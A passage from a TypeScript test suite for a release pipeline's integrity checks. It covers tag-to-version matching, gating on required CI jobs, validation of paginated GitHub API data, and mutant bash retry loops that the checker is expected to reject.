    "git/tags/$TAG_OBJECT_SHA",
    ".sha == $tag_object_sha and .tag == $tag",
    '.type == "commit" and .sha == $sha',
    '.type == "tag" and .sha == $sha'
  ].map((needle) => mutationMatchCount(releaseWorkflow, needle));
  const transactionTagProofCounts = [
    "git/ref/tags/$TAG",
    "git/tags/$TAG_OBJECT_SHA",
    ".sha == $tag_object_sha and .tag == $tag",
    '.type == "commit" and .sha == $sha',
    '.type == "tag" and .sha == $sha'
  ].map((needle) => mutationMatchCount(inputs.releaseTransaction, needle));
  const completeTagProofCounts = tagProofCounts.map((count, index) => count + (transactionTagProofCounts[index] ?? 0));
  if (
    !releaseTransactionHasCanonicalLf ||
    !exactKeys(githubPrepareStep ?? null, ["env", "name", "run", "shell", "working-directory"]) ||
    githubPrepareStep?.shell !== "/bin/bash --noprofile --norc -p -e -o pipefail {0}" ||
    githubPrepareStep?.["working-directory"] !== `\${{ runner.temp }}/release-handoff` ||
    digest(runBody(githubPrepareStep)) !== SPLIT_CONTRACT_SHA256.githubPrepareRun ||
    recordDigest(githubPrepareStep?.env) !== SPLIT_CONTRACT_SHA256.githubPrepareEnv ||
    !exactKeys(githubTransactionStep ?? null, ["env", "name", "run", "shell", "working-directory"]) ||
    githubTransactionStep?.shell !== "/bin/bash --noprofile --norc -p -e -o pipefail {0}" ||
    githubTransactionStep?.["working-directory"] !== `\${{ runner.temp }}/release-handoff` ||
    digest(runBody(githubTransactionStep)) !== SPLIT_CONTRACT_SHA256.githubTransactionRun ||
    recordDigest(githubTransactionStep?.env) !== SPLIT_CONTRACT_SHA256.githubTransactionEnv ||
    !exactKeys(fullArchiveStep ?? null, ["env", "name", "run", "shell"]) ||
    fullArchiveStep?.shell !== "/bin/bash --noprofile --norc -p -e -o pipefail {0}" ||
    !fullArchiveRun.includes(SPLIT_FULL_ARCHIVE_MANIFEST_BINDING) ||
    mutationMatchCount(preflightRun, SPLIT_RELEASE_ASSET_ASSIGNMENT_BODY) !== 1 ||
    mutationMatchCount(runBody(githubPrepareStep), SPLIT_RELEASE_ASSET_ASSIGNMENT_BODY) !== 1 ||
    SPLIT_RELEASE_ASSET_INVENTORY.length !== 8 ||
    githubReleaseTransactionProblems(inputs.release, inputs.releaseTransaction).length !== 0 ||
    !releaseWorkflow.includes("Download exact CI-gated Basic MCPB release asset") ||
    !releaseWorkflow.includes("Re-verify exact CI-gated Basic MCPB release asset") ||
    releaseWorkflow.includes("npm run mcpb:build") ||
    !releaseWorkflow.includes("npm run mcpb:verify") ||
    !releaseWorkflow.includes("build_artifact_id:") ||
    !releaseWorkflow.includes("build_artifact_digest:") ||
    !releaseWorkflow.includes("npm_build_artifact_digest:") ||
    !releaseWorkflow.includes("content_manifest_sha256: process.env.CONTENT_SHA256") ||
    !releaseWorkflow.includes("sbom_sha256: process.env.SBOM_SHA256") ||
    !releaseWorkflow.includes("third_party_licenses_sha256: process.env.LICENSES_SHA256") ||
    !releaseWorkflow.includes("Existing release provenance does not identify this source/artifact") ||
    JSON.stringify(tagProofCounts) !== JSON.stringify([4, 2, 2, 2, 2]) ||
    JSON.stringify(transactionTagProofCounts) !== JSON.stringify([2, 1, 1, 1, 1]) ||
    JSON.stringify(completeTagProofCounts) !== JSON.stringify([6, 3, 3, 3, 3]) ||
    !releaseWorkflow.includes("--verify-tag") ||
    !releaseWorkflow.includes("--draft") ||
    releaseWorkflow.includes(SPLIT_RELEASE_DIRECTIVE_PATH) ||
    SPLIT_FORBIDDEN_PUBLICATION_MARKERS.some((marker) => releaseWorkflow.includes(marker)) ||
    allReleaseSteps.some((step) => SPLIT_FORBIDDEN_PUBLICATION_MARKERS.some((marker) => runBody(step).includes(marker)))
  ) {
    return fail("registry-release");
  }
  return [];
}

function mcpbContractProblems(inputs: Parameters<typeof legacyMcpbContractProblems>[0]): string[] {
  const legacyProblems = legacyMcpbContractProblems(inputs);
  let splitCandidate = false;
  try {
    const jobs = yamlRecord(yamlRecord(load(inputs.release))?.jobs);
    splitCandidate = ["verify", "npm_publish", "github_release", "mcp_registry"].some((jobId) => jobId in (jobs ?? {}));
  } catch {
    // D-98 (2026-12-11): a release workflow that cannot be parsed cannot satisfy the exact split
    // topology either, so it reports the split contract problem next to the parse diagnostic.
    // The frozen matrix's `github_release` guard mutant lands here because that job now carries
    // one reviewed job-level `if:`, and a second `if:` key is not parseable YAML. No mutation
    // call, matcher or case node changed.
    return [...legacyProblems, MCPB_SPLIT_RELEASE_CONTRACT_PROBLEM];
  }
  if (!splitCandidate) return legacyProblems;
  const replacedLegacyProblems = new Set([
    NPM_PROVENANCE_CONTRACT_PROBLEM,
    MCP_REGISTRY_WORKFLOW_CONTRACT_PROBLEM,
    MCPB_RELEASE_STATE_CONTRACT_PROBLEM,
    MCPB_CI_ARTIFACT_CONTRACT_PROBLEM
  ]);
  return [
    ...legacyProblems.filter((problem) => !replacedLegacyProblems.has(problem)),
    ...mcpbSplitReleaseProblems(inputs)
  ];
}

function assertMcpRegistryTrackedManifestContract(serverSource: string, packageSource: string) {
  const server = JSON.parse(serverSource) as Record<string, unknown>;
  const pkg = JSON.parse(packageSource) as Record<string, unknown>;
  expect(server.version).toBe(pkg.version);
  expect(pkg.name).toBe(MCP_REGISTRY_PACKAGE);
  expect(pkg.mcpName).toBe(MCP_REGISTRY_NAME);
  expect(Array.isArray(server.packages)).toBe(true);
  for (const packageEntry of server.packages as Array<Record<string, unknown>>) {
    expect(packageEntry.version).toBe(pkg.version);
  }
}

describe("release identity and exact required-job gate", () => {
  it("accepts only the tag derived from package.json version", () => {
    expect(assertReleaseTagMatchesVersion("v3.12.0-rc.10", "3.12.0-rc.10")).toBe("v3.12.0-rc.10");
    const releaseSource = readFileSync(new URL("../.github/workflows/release.yml", import.meta.url), "utf8");
    expect(releaseTriggerProblems(releaseSource)).toEqual([]);
    expect(
      releaseTriggerProblems('name: Release\non:\n  push:\n    tags: ["v*"]\n  workflow_dispatch:\njobs: {}\n')
    ).toEqual([RELEASE_TRIGGER_PROBLEM]);
    expect(releaseTriggerProblems('name: Release\non:\n  push:\n    tags: ["*"]\njobs: {}\n')).toEqual([
      RELEASE_TRIGGER_PROBLEM
    ]);
  });

  it("rejects a different or missing trigger tag (NEGATIVE control)", () => {
    expect(() => assertReleaseTagMatchesVersion("v3.12.0-rc.9", "3.12.0-rc.10")).toThrow(
      /does not match package version/
    );
    expect(() => assertReleaseTagMatchesVersion("", "3.12.0-rc.10")).toThrow(/tag is missing/);
  });

  it("requires one successful job for every exact context", () => {
    expect(evaluateChecks(allSuccessful())).toEqual({
      state: "ready",
      succeeded: REQUIRED_RELEASE_CHECKS,
      missing: [],
      pending: [],
      failed: []
    });
  });

  it("does not let an extra job hide a missing context (NEGATIVE control)", () => {
    const jobs = allSuccessful().filter((item) => item.name !== "oia");
    jobs.push(job("lint-extra", 22));
    const result = evaluateChecks(jobs);
    expect(result.state).toBe("pending");
    expect(result.succeeded).toHaveLength(REQUIRED_RELEASE_CHECKS.length - 1);
    expect(result.missing).toEqual(["oia"]);
  });

  it("selects the unique maximum attempt per name independent of response order", () => {
    const rerun = { ...TRUSTED_CI_RUN, run_attempt: 2 };
    const oldSuccessNewFailure = [...allSuccessful(), job("coverage", 40, "failure", "completed", 2)];
    const expectedFailure = {
      state: "failed",
      failed: [{ name: "coverage", conclusion: "failure" }]
    };
    expect(evaluateReleaseChecks(oldSuccessNewFailure, rerun, TRUSTED_SOURCE_SHA)).toMatchObject(expectedFailure);
    expect(evaluateReleaseChecks([...oldSuccessNewFailure].reverse(), rerun, TRUSTED_SOURCE_SHA)).toMatchObject(
      expectedFailure
    );

    const oldFailureNewSuccess = allSuccessful().map((item) =>
      item.name === "coverage" ? job("coverage", 41, "failure") : item
    );
    oldFailureNewSuccess.push(job("coverage", 42, "success", "completed", 2));
    expect(evaluateReleaseChecks(oldFailureNewSuccess, rerun, TRUSTED_SOURCE_SHA).state).toBe("ready");
    expect(evaluateReleaseChecks([...oldFailureNewSuccess].reverse(), rerun, TRUSTED_SOURCE_SHA).state).toBe("ready");

    const pendingMaximum = [...allSuccessful(), job("docs", 43, null, "in_progress", 2)];
    expect(evaluateReleaseChecks(pendingMaximum, rerun, TRUSTED_SOURCE_SHA)).toMatchObject({
      state: "pending",
      pending: ["docs"]
    });

    const duplicateMaximum = [
      ...allSuccessful(),
      job("audit", 44, "success", "completed", 2),
      job("audit", 45, "success", "completed", 2)
    ];
    expect(() => evaluateReleaseChecks(duplicateMaximum, rerun, TRUSTED_SOURCE_SHA)).toThrow(
      /duplicate required CI job in exact workflow-run attempt 2: audit/
    );

    const duplicateOldAttempt = [
      ...allSuccessful(),
      job("smoke", 46, "failure"),
      job("smoke", 47, "success", "completed", 2)
    ];
    expect(evaluateReleaseChecks(duplicateOldAttempt, rerun, TRUSTED_SOURCE_SHA).state).toBe("ready");

    for (const id of [undefined, 0, 1.5, Number.MAX_SAFE_INTEGER + 1, "30726087813"]) {
      expect(() => evaluateReleaseChecks(allSuccessful(), { ...TRUSTED_CI_RUN, id }, TRUSTED_SOURCE_SHA)).toThrow(
        /trusted CI workflow run identity diverged/
      );
    }
    for (const divergentRun of [
      { ...TRUSTED_CI_RUN, name: "Other" },
      { ...TRUSTED_CI_RUN, path: ".github/workflows/other.yml" },
      { ...TRUSTED_CI_RUN, event: "workflow_dispatch" },
      { ...TRUSTED_CI_RUN, head_branch: "topic" },
      { ...TRUSTED_CI_RUN, head_sha: "f".repeat(40) },
      { ...TRUSTED_CI_RUN, run_attempt: 0 },
      { ...TRUSTED_CI_RUN, run_attempt: 1.5 },
      { ...TRUSTED_CI_RUN, status: "" }
    ]) {
      expect(() => evaluateReleaseChecks(allSuccessful(), divergentRun, TRUSTED_SOURCE_SHA)).toThrow(
        /trusted CI workflow run identity diverged/
      );
    }
    expect(() => evaluateReleaseChecks(allSuccessful(), TRUSTED_CI_RUN, "f".repeat(40))).toThrow(
      /trusted CI workflow run identity diverged/
    );

    const valid = allSuccessful();
    for (const foreign of [
      { ...job("coverage", 60), id: 0 },
      { ...job("coverage", 60), id: Number.MAX_SAFE_INTEGER + 1 },
      { ...job("coverage", 60), run_id: String(TRUSTED_CI_RUN.id) },
      { ...job("coverage", 60), run_id: TRUSTED_CI_RUN.id + 1 },
      { ...job("coverage", 60), run_attempt: 2 },
      { ...job("coverage", 60), head_sha: "f".repeat(40) },
      { ...job("coverage", 60), workflow_name: "Other" }
    ]) {
      expect(() => evaluateReleaseChecks([...valid, foreign], TRUSTED_CI_RUN, TRUSTED_SOURCE_SHA)).toThrow(
        /coverage diverged from the exact workflow-run identity/
      );
    }
    const duplicateId = allSuccessful().map((item) =>
      item.name === "audit" ? { ...item, id: allSuccessful()[0]?.id ?? 1 } : item
    );
    expect(() => evaluateChecks(duplicateId)).toThrow(/duplicate CI job id/);
    expect(() => evaluateChecks([{ name: "unrelated" } as unknown as WorkflowJob, ...allSuccessful()])).toThrow(
      /CI job unrelated diverged/
    );
    expect(() => evaluateReleaseChecks({}, TRUSTED_CI_RUN, TRUSTED_SOURCE_SHA)).toThrow(/must be an array/);
    expect(
      evaluateReleaseChecks(allSuccessful(), { ...TRUSTED_CI_RUN, status: "in_progress" }, TRUSTED_SOURCE_SHA)
    ).toMatchObject({ state: "pending", pending: ["CI workflow run"] });
  });

  it("distinguishes in-progress from completed non-success jobs", async () => {
    await assertNpmCiWorkflowContract();
    const pending = allSuccessful().map((item) => (item.name === "docs" ? job("docs", 50, null, "in_progress") : item));
    expect(evaluateChecks(pending)).toMatchObject({ state: "pending", pending: ["docs"] });

    const skipped = allSuccessful().map((item) => (item.name === "smoke" ? job("smoke", 51, "skipped") : item));
    expect(evaluateChecks(skipped)).toMatchObject({
      state: "failed",
      failed: [{ name: "smoke", conclusion: "skipped" }]
    });

    const release = {
      id: 10,
      tag_name: "v4.0.0-rc.2",
      draft: true,
      prerelease: true
    };
    const asset = releaseAsset("candidate.mcpb", 11);
    expect(flattenPaginatedArrays([[]], "release")).toEqual([]);
    expect(flattenPaginatedArrays([[]], "asset")).toEqual([]);
    expect(flattenPaginatedArrays([[release], [{ ...release, id: 12 }]], "release")).toEqual([
      release,
      { ...release, id: 12 }
    ]);
    expect(flattenPaginatedArrays([[asset]], "asset")).toEqual([asset]);
    expect(() => flattenPaginatedArrays([[release], [{ ...release }]], "release")).toThrow(/duplicate id/);
    expect(() => flattenPaginatedArrays([[asset], [{ ...asset, name: "other.mcpb" }]], "asset")).toThrow(
      /duplicate id/
    );

    for (const malformed of [[], {}, null, [null], [{}], [[null]], [[{}]]]) {
      expect(() => flattenPaginatedArrays(malformed, "release")).toThrow(/paginated/);
    }
    for (const invalidRelease of [
      { ...release, id: 0 },
      { ...release, id: 1.5 },
      { ...release, id: Number.MAX_SAFE_INTEGER + 1 },
      { ...release, id: "10" },
      { ...release, tag_name: "" },
      { ...release, draft: "true" },
      { ...release, prerelease: "true" },
      { ...release, prerelease: undefined }
    ]) {
      expect(() => flattenPaginatedArrays([[invalidRelease]], "release")).toThrow(/invalid identity/);
    }
    for (const invalidAsset of [
      { ...asset, id: 0 },
      { ...asset, id: 1.5 },
      { ...asset, id: Number.MAX_SAFE_INTEGER + 1 },
      { ...asset, id: "11" },
      { ...asset, name: "" },
      { ...asset, state: "" },
      { ...asset, content_type: "" },
      { ...asset, size: -1 },
      { ...asset, size: 1.5 },
      { ...asset, size: Number.MAX_SAFE_INTEGER + 1 },
      { ...asset, size: "11" },
      { ...asset, digest: 42 },
      { ...asset, digest: `sha256:${"A".repeat(64)}` },
      { ...asset, digest: "sha256:short" }
    ]) {
      expect(() => flattenPaginatedArrays([[invalidAsset]], "asset")).toThrow(/invalid identity/);
    }
    expect(flattenPaginatedArrays([[{ ...asset, digest: null }]], "asset")).toEqual([{ ...asset, digest: null }]);

    const run = { ...TRUSTED_CI_RUN };
    expect(flattenPaginatedField([{ total_count: 0, workflow_runs: [] }], "workflow_runs")).toEqual([]);
    expect(
      flattenPaginatedField(
        [
          { total_count: 2, workflow_runs: [run] },
          { total_count: 2, workflow_runs: [{ ...run, id: run.id + 1 }] }
        ],
        "workflow_runs"
      )
    ).toEqual([run, { ...run, id: run.id + 1 }]);
    const oneJob = job("lint", 70);
    expect(flattenPaginatedField([{ total_count: 1, jobs: [oneJob] }], "jobs")).toEqual([oneJob]);
    const oneArtifact = {
      id: 71,
      name: "mcpb-basic-candidate-1",
      expired: false,
      digest: `sha256:${"7".repeat(64)}`
    };
    expect(flattenPaginatedField([{ total_count: 1, artifacts: [oneArtifact] }], "artifacts")).toEqual([oneArtifact]);
    expect(() =>
      flattenPaginatedField(
        [
          { total_count: 2, workflow_runs: [run] },
          { total_count: 2, workflow_runs: [{ ...run }] }
        ],
        "workflow_runs"
      )
    ).toThrow(/duplicate id/);
    expect(() =>
      flattenPaginatedField([{ total_count: 2, jobs: [oneJob, { ...oneJob, name: "other" }] }], "jobs")
    ).toThrow(/duplicate id/);
    expect(() =>
      flattenPaginatedField(
        [{ total_count: 2, artifacts: [oneArtifact, { ...oneArtifact, name: "other" }] }],
        "artifacts"
      )
    ).toThrow(/duplicate id/);
    for (const malformed of [
      [],
      {},
      null,
      [[]],
      [{}],
      [{ total_count: -1, workflow_runs: [] }],
      [{ total_count: 1.5, workflow_runs: [] }],
      [{ total_count: Number.MAX_SAFE_INTEGER + 1, workflow_runs: [] }],
      [{ total_count: "0", workflow_runs: [] }],
      [{ total_count: 0, workflow_runs: null }],
      [{ total_count: 1, workflow_runs: [null] }],
      [{ total_count: 1, workflow_runs: [[]] }],
      [{ total_count: 1, workflow_runs: [{}] }],
      [{ total_count: 0, workflow_runs: [run] }],
      [{ total_count: 2, workflow_runs: [run] }],
      [
        { total_count: 2, workflow_runs: [run] },
        { total_count: 3, workflow_runs: [{ ...run, id: run.id + 1 }] }
      ]
    ]) {
      expect(() => flattenPaginatedField(malformed, "workflow_runs")).toThrow(/paginated/);
    }
    for (const malformedRun of [
      { ...run, id: 0 },
      { ...run, id: "1" },
      { ...run, id: Number.MAX_SAFE_INTEGER + 1 },
      { ...run, name: "" },
      { ...run, path: "" },
      { ...run, event: "" },
      { ...run, head_branch: "" },
      { ...run, head_sha: "not-a-sha" },
      { ...run, run_attempt: 0 },
      { ...run, run_attempt: 1.5 },
      { ...run, run_attempt: Number.MAX_SAFE_INTEGER + 1 },
      { ...run, run_attempt: "1" },
      { ...run, status: "" }
    ]) {
      expect(() => flattenPaginatedField([{ total_count: 1, workflow_runs: [malformedRun] }], "workflow_runs")).toThrow(
        /invalid identity/
      );
    }
    for (const malformedJob of [
      { ...oneJob, id: "70" },
      { ...oneJob, id: 0 },
      { ...oneJob, id: 1.5 },
      { ...oneJob, id: Number.MAX_SAFE_INTEGER + 1 },
      { ...oneJob, name: "" },
      { ...oneJob, run_id: 0 },
      { ...oneJob, run_id: 1.5 },
      { ...oneJob, run_id: Number.MAX_SAFE_INTEGER + 1 },
      { ...oneJob, run_id: String(oneJob.run_id) },
      { ...oneJob, run_attempt: 0 },
      { ...oneJob, run_attempt: 1.5 },
      { ...oneJob, run_attempt: Number.MAX_SAFE_INTEGER + 1 },
      { ...oneJob, run_attempt: "1" },
      { ...oneJob, head_sha: "not-a-sha" },
      { ...oneJob, workflow_name: "" },
      { ...oneJob, status: "" },
      { ...oneJob, conclusion: 1 }
    ]) {
      expect(() => flattenPaginatedField([{ total_count: 1, jobs: [malformedJob] }], "jobs")).toThrow(
        /invalid identity/
      );
    }
    for (const malformedArtifact of [
      { ...oneArtifact, id: 0 },
      { ...oneArtifact, id: 1.5 },
      { ...oneArtifact, id: Number.MAX_SAFE_INTEGER + 1 },
      { ...oneArtifact, id: "71" },
      { ...oneArtifact, name: "" },
      { ...oneArtifact, expired: "false" },
      { ...oneArtifact, digest: undefined },
      { ...oneArtifact, digest: 42 },
      { ...oneArtifact, digest: `sha256:${"A".repeat(64)}` }
    ]) {
      expect(() => flattenPaginatedField([{ total_count: 1, artifacts: [malformedArtifact] }], "artifacts")).toThrow(
        /invalid identity/
      );
    }
    expect(
      flattenPaginatedField([{ total_count: 1, artifacts: [{ ...oneArtifact, digest: null }] }], "artifacts")
    ).toEqual([{ ...oneArtifact, digest: null }]);
    expect(() => flattenPaginatedField([{ total_count: 0, other: [] }], "workflow_runs")).toThrow(/invalid envelope/);
    expect(() => flattenPaginatedField([{ total_count: 0, workflow_runs: [] }], "unknown")).toThrow(
      /unknown paginated/
    );

    const retryPairSpec: RetryBoundPaginationSpec = {
      loop: "for (( page_attempt=1; page_attempt<=2; page_attempt++ )); do",
      read: "if ! PAGES=$(gh_read api --paginate --slurp",
      readFailure: "strict read remained unstable",
      readWait: "sleep 1",
      decode:
        "if ! ITEMS=$(printf '%s' \"$PAGES\" | node scripts/check-release-integrity.mjs flatten-pages release); then",
      decodeWait: "sleep 1",
      terminal: 'if [ "$page_attempt" -eq 2 ]; then',
      failure: "strict pages remained unstable",
      consume: "COUNT=$(printf"
    };
    const retryPairPositive = `for (( page_attempt=1; page_attempt<=2; page_attempt++ )); do
  if ! PAGES=$(gh_read api --paginate --slurp "releases?per_page=100"); then
    if [ "$page_attempt" -eq 2 ]; then
      echo "strict read remained unstable"
      exit 1
    fi
    sleep 1
    continue
  fi
  if ! ITEMS=$(printf '%s' "$PAGES" | node scripts/check-release-integrity.mjs flatten-pages release); then
    if [ "$page_attempt" -eq 2 ]; then
      echo "strict pages remained unstable"
      exit 1
    fi
    sleep 1
    continue
  fi
  COUNT=$(printf '%s' "$ITEMS" | jq 'length')
done`;
    const retryPairUnguardedDecoder = `for (( page_attempt=1; page_attempt<=2; page_attempt++ )); do
  if ! PAGES=$(gh_read api --paginate --slurp "releases?per_page=100"); then
    if [ "$page_attempt" -eq 2 ]; then
      echo "strict read remained unstable"
      exit 1
    fi
    sleep 1
    continue
  fi
  ITEMS=$(printf '%s' "$PAGES" | node scripts/check-release-integrity.mjs flatten-pages release)
  if [ "$page_attempt" -eq 2 ]; then
    echo "strict pages remained unstable"
    exit 1
  fi
  sleep 1
  continue
  COUNT=$(printf '%s' "$ITEMS" | jq 'length')
done`;
    const retryPairWithoutContinue = `for (( page_attempt=1; page_attempt<=2; page_attempt++ )); do
  if ! PAGES=$(gh_read api --paginate --slurp "releases?per_page=100"); then
    if [ "$page_attempt" -eq 2 ]; then
      echo "strict read remained unstable"
      exit 1
    fi
    sleep 1
    continue
  fi
  if ! ITEMS=$(printf '%s' "$PAGES" | node scripts/check-release-integrity.mjs flatten-pages release); then
    if [ "$page_attempt" -eq 2 ]; then
      echo "strict pages remained unstable"
      exit 1
    fi
    sleep 1
  fi
  COUNT=$(printf '%s' "$ITEMS" | jq 'length')
done`;
    const retryPairTransportWithoutContinue = `for (( page_attempt=1; page_attempt<=2; page_attempt++ )); do
  if ! PAGES=$(gh_read api --paginate --slurp "releases?per_page=100"); then
    if [ "$page_attempt" -eq 2 ]; then
      echo "strict read remained unstable"
      exit 1
    fi
    sleep 1
  fi
  if ! ITEMS=$(printf '%s' "$PAGES" | node scripts/check-release-integrity.mjs flatten-pages release); then
    if [ "$page_attempt" -eq 2 ]; then
      echo "strict pages remained unstable"
      exit 1
    fi
    sleep 1
    continue
  fi
  COUNT=$(printf '%s' "$ITEMS" | jq 'length')
done`;
    const retryPairDecodedRewrite = `for (( page_attempt=1; page_attempt<=2; page_attempt++ )); do
  if ! PAGES=$(gh_read api --paginate --slurp "releases?per_page=100"); then
    if [ "$page_attempt" -eq 2 ]; then
      echo "strict read remained unstable"
      exit 1
    fi
    sleep 1
    continue
  fi
  if ! ITEMS=$(printf '%s' "$PAGES" | node scripts/check-release-integrity.mjs flatten-pages release); then
    if [ "$page_attempt" -eq 2 ]; then
      echo "strict pages remained unstable"
      exit 1
    fi
    sleep 1
    continue
  fi
  ITEMS=$(printf '%s' "$ITEMS" | jq 'unique_by(.id)')
  COUNT=$(printf '%s' "$ITEMS" | jq 'length')
done`;
    const retryPairWithoutExit = `for (( page_attempt=1; page_attempt<=2; page_attempt++ )); do
  if ! PAGES=$(gh_read api --paginate --slurp "releases?per_page=100"); then
    if [ "$page_attempt" -eq 2 ]; then
      echo "strict read remained unstable"
      exit 1
    fi
    sleep 1
    continue
  fi
  if ! ITEMS=$(printf '%s' "$PAGES" | node scripts/check-release-integrity.mjs flatten-pages release); then
    if [ "$page_attempt" -eq 2 ]; then
      echo "strict pages remained unstable"
      true
    fi
    sleep 1
    continue
  fi
  COUNT=$(printf '%s' "$ITEMS" | jq 'length')
done`;
    const retryPairPrematureClose = `for (( page_attempt=1; page_attempt<=2; page_attempt++ )); do
  if ! PAGES=$(gh_read api --paginate --slurp "releases?per_page=100"); then
    if [ "$page_attempt" -eq 2 ]; then
      echo "strict read remained unstable"
      exit 1
    fi
    sleep 1
    continue
  fi
  if ! ITEMS=$(printf '%s' "$PAGES" | node scripts/check-release-integrity.mjs flatten-pages release); then
  fi
  if [ "$page_attempt" -eq 2 ]; then
    echo "strict pages remained unstable"
    exit 1
  fi
  sleep 1
  continue
  COUNT=$(printf '%s' "$ITEMS" | jq 'length')
done`;
    const retryPairEarlyTransportContinue = `for (( page_attempt=1; page_attempt<=2; page_attempt++ )); do
  if ! PAGES=$(gh_read api --paginate --slurp "releases?per_page=100"); then
    continue
    if [ "$page_attempt" -eq 2 ]; then
      echo "strict read remained unstable"
      exit 1
    fi
    sleep 1
    continue
  fi
  if ! ITEMS=$(printf '%s' "$PAGES" | node scripts/check-release-integrity.mjs flatten-pages release); then
    if [ "$page_attempt" -eq 2 ]; then
      echo "strict pages remained unstable"
      exit 1
    fi
    sleep 1
    continue
  fi
  COUNT=$(printf '%s' "$ITEMS" | jq 'length')
done`;
    const retryPairEarlyDecodeContinue = `for (( page_attempt=1; page_attempt<=2; page_attempt++ )); do
  if ! PAGES=$(gh_read api --paginate --slurp "releases?per_page=100"); then
    if [ "$page_attempt" -eq 2 ]; then
      echo "strict read remained unstable"
      exit 1
    fi
    sleep 1
    continue
  fi
  if ! ITEMS=$(printf '%s' "$PAGES" | node scripts/check-release-integrity.mjs flatten-pages release); then
    continue
    if [ "$page_attempt" -eq 2 ]; then
      echo "strict pages remained unstable"
      exit 1
    fi
    sleep 1
    continue
  fi
  COUNT=$(printf '%s' "$ITEMS" | jq 'length')
done`;
    const retryPairBeforeReadExitSuccess = `for (( page_attempt=1; page_attempt<=2; page_attempt++ )); do
  exit 0
  if ! PAGES=$(gh_read api --paginate --slurp "releases?per_page=100"); then
    if [ "$page_attempt" -eq 2 ]; then
      echo "strict read remained unstable"
      exit 1
    fi
    sleep 1
    continue
  fi
  if ! ITEMS=$(printf '%s' "$PAGES" | node scripts/check-release-integrity.mjs flatten-pages release); then
    if [ "$page_attempt" -eq 2 ]; then
      echo "strict pages remained unstable"
      exit 1
    fi
    sleep 1
    continue
  fi
  COUNT=$(printf '%s' "$ITEMS" | jq 'length')
done`;
    const retryPairBeforeReadContinue = `for (( page_attempt=1; page_attempt<=2; page_attempt++ )); do
  continue
  if ! PAGES=$(gh_read api --paginate --slurp "releases?per_page=100"); then
    if [ "$page_attempt" -eq 2 ]; then
      echo "strict read remained unstable"
      exit 1
    fi
    sleep 1
    continue
  fi
  if ! ITEMS=$(printf '%s' "$PAGES" | node scripts/check-release-integrity.mjs flatten-pages release); then
    if [ "$page_attempt" -eq 2 ]; then
      echo "strict pages remained unstable"
      exit 1
    fi
    sleep 1
    continue
  fi
  COUNT=$(printf '%s' "$ITEMS" | jq 'length')
done`;
    const retryPairTransportExitSuccess = `for (( page_attempt=1; page_attempt<=2; page_attempt++ )); do
  if ! PAGES=$(gh_read api --paginate --slurp "releases?per_page=100"); then
    exit 0
    if [ "$page_attempt" -eq 2 ]; then
      echo "strict read remained unstable"
      exit 1
    fi
    sleep 1
    continue
  fi
  if ! ITEMS=$(printf '%s' "$PAGES" | node scripts/check-release-integrity.mjs flatten-pages release); then
    if [ "$page_attempt" -eq 2 ]; then
      echo "strict pages remained unstable"
      exit 1
    fi
    sleep 1
    continue
  fi
  COUNT=$(printf '%s' "$ITEMS" | jq 'length')
done`;
    const retryPairDecodeExitSuccess = `for (( page_attempt=1; page_attempt<=2; page_attempt++ )); do
  if ! PAGES=$(gh_read api --paginate --slurp "releases?per_page=100"); then
    if [ "$page_attempt" -eq 2 ]; then
      echo "strict read remained unstable"
      exit 1
    fi
    sleep 1
    continue
  fi
  if ! ITEMS=$(printf '%s' "$PAGES" | node scripts/check-release-integrity.mjs flatten-pages release); then
    exit 0
    if [ "$page_attempt" -eq 2 ]; then
      echo "strict pages remained unstable"
      exit 1
    fi
    sleep 1
    continue
  fi
  COUNT=$(printf '%s' "$ITEMS" | jq 'length')
done`;
    expect(retryBoundPaginationPairProblems(retryPairPositive, retryPairSpec)).toEqual([]);
    for (const invalidPair of [
      retryPairUnguardedDecoder,
      retryPairWithoutContinue,
      retryPairTransportWithoutContinue,
      retryPairDecodedRewrite,
      retryPairWithoutExit,
      retryPairPrematureClose,
      retryPairEarlyTransportContinue,
      retryPairEarlyDecodeContinue,
      retryPairBeforeReadExitSuccess,
      retryPairBeforeReadContinue,
      retryPairTransportExitSuccess,
      retryPairDecodeExitSuccess
    ]) {
      expect(retryBoundPaginationPairProblems(invalidPair, retryPairSpec)).toContain(WRITE_AWARE_PAGINATION_PROBLEM);
    }

    const compoundPairSpec: CompoundPaginationPairSpec = {
      read: "if ! ASSET_PAGES=$(read_pages)",
      decode: '! ASSETS=$(strict_decode "$ASSET_PAGES"); then',
      terminal: 'if [ "$page_attempt" -eq 2 ]; then',
      failure: "asset pages remained unstable",
      reset: 'PREVIOUS_INVENTORY=""',
      wait: "sleep 1",
      consume: "STATE=$(consume"
    };
    const compoundPairPositive = `if ! ASSET_PAGES=$(read_pages) || ! ASSETS=$(strict_decode "$ASSET_PAGES"); then
  if [ "$page_attempt" -eq 2 ]; then
    echo "asset pages remained unstable"
    exit 1
  fi
  PREVIOUS_INVENTORY=""
  sleep 1
  continue
fi
STATE=$(consume "$ASSETS")`;
    const compoundPairConjunctive = `if ! ASSET_PAGES=$(read_pages) && ! ASSETS=$(strict_decode "$ASSET_PAGES"); then
  if [ "$page_attempt" -eq 2 ]; then
    echo "asset pages remained unstable"
    exit 1
  fi
  PREVIOUS_INVENTORY=""
  sleep 1
  continue
fi
STATE=$(consume "$ASSETS")`;
    const compoundPairPrematureClose = `if ! ASSET_PAGES=$(read_pages) || ! ASSETS=$(strict_decode "$ASSET_PAGES"); then
fi
if [ "$page_attempt" -eq 2 ]; then
  echo "asset pages remained unstable"
  exit 1
fi
PREVIOUS_INVENTORY=""
sleep 1
continue
fi
STATE=$(consume "$ASSETS")`;
    expect(compoundPaginationPairProblems(compoundPairPositive, compoundPairSpec)).toEqual([]);
    for (const invalidCompoundPair of [compoundPairConjunctive, compoundPairPrematureClose]) {
      expect(compoundPaginationPairProblems(invalidCompoundPair, compoundPairSpec)).toContain(
        WRITE_AWARE_PAGINATION_PROBLEM
      );
    }

    const ambiguitySpec: ReleaseTagAmbiguitySpec = {
      loop: "for (( page_attempt=1; page_attempt<=2; page_attempt++ )); do",
      count: "COUNT=$(count_exact_tag)",
      guard: 'if [ "$COUNT" -gt 1 ]; then',
      failure: "duplicate releases for tag",
      projection: "INVENTORY=$(project"
    };
    const ambiguityPositive = `for (( page_attempt=1; page_attempt<=2; page_attempt++ )); do
  COUNT=$(count_exact_tag)
  if [ "$COUNT" -gt 1 ]; then
    echo "duplicate releases for tag"
    exit 1
  fi
  INVENTORY=$(project "$RELEASES")
done`;
    const ambiguityFailOpen = `for (( page_attempt=1; page_attempt<=2; page_attempt++ )); do
  COUNT=$(count_exact_tag)
  if [ "$COUNT" -gt 1 ]; then
    echo "duplicate releases for tag"
    exit 0
  fi
